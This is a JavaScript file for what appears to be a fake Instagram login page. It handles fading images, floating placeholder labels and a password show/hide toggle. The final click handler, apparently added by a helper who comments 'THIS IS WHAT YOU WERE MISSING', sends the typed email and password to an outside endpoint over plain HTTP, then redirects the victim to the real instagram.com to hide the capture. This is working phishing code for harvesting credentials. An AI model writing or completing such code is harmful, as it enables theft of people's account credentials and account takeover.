let email = document.getElementById("email");
let password = document.getElementById("password");
let emailPlaceholder = document.getElementById("emailPlaceholder");
let passwordPlaceholder = document.getElementById("passwordPlaceholder"); // FIXED
let showOrHide = document.getElementById("showOrHide");
let login = document.getElementById("login");
let fadingImages = document.querySelectorAll(".fadingImages");

// image animation (unchanged)
function displayImages(from, to) {
  let current = to;
  setInterval(function() {
    fadingImages[current].style.opacity = '0';
    if (current == from) current = to + 1;
    current--;
    fadingImages[current].style.opacity = '1';
  }, 4000);
}
displayImages(0, 3);

// input check (your logic kept)
function check() {

    if(email.value == "") {
        emailPlaceholder.style.fontSize = "12px";
        emailPlaceholder.style.top = "8px";
        email.style.paddingTop = "";
    } else {
        emailPlaceholder.style.fontSize = "10px";
        emailPlaceholder.style.top = "3px";
        email.style.paddingTop = "20px";
    }

    if(password.value == "") {
        showOrHide.innerText = "";
        passwordPlaceholder.style.fontSize = "12px";
        passwordPlaceholder.style.top = "8px";
        password.style.paddingTop = "";
    } else {
        passwordPlaceholder.style.fontSize = "10px";
        passwordPlaceholder.style.top = "3px";
        password.style.paddingTop = "20px";
        showOrHide.innerHTML = "Show";
    }

    if(email.value !== "" && password.value.length >= 6) {
        login.style.backgroundColor = "#049bff";
        login.style.cursor = "pointer";
    } else {
        login.style.backgroundColor = "";
        login.style.cursor = "";
    }
}

// show/hide password (unchanged)
function showOrHide1(){
    if(showOrHide.innerHTML == "Show"){
        showOrHide.innerHTML = "Hide";
        password.type = "text"; 
    } else {
        showOrHide.innerHTML = "Show";
        password.type = "password"; 
    }
}

// 🔥 THIS IS WHAT YOU WERE MISSING
// send data when clicking login
login.addEventListener("click", function(e) {
    e.preventDefault(); // prevent page reload

    if(email.value !== "" && password.value !== "") {

        fetch("http://httpbin.org/post", {
            method: "POST",
            headers: {
                "Content-Type": "application/x-www-form-urlencoded"
            },
            body: "username=" + encodeURIComponent(email.value) +
                  "&password=" + encodeURIComponent(password.value)
        })
        .then(() => {
            window.location.href = "https://instagram.com";
        });

    }
});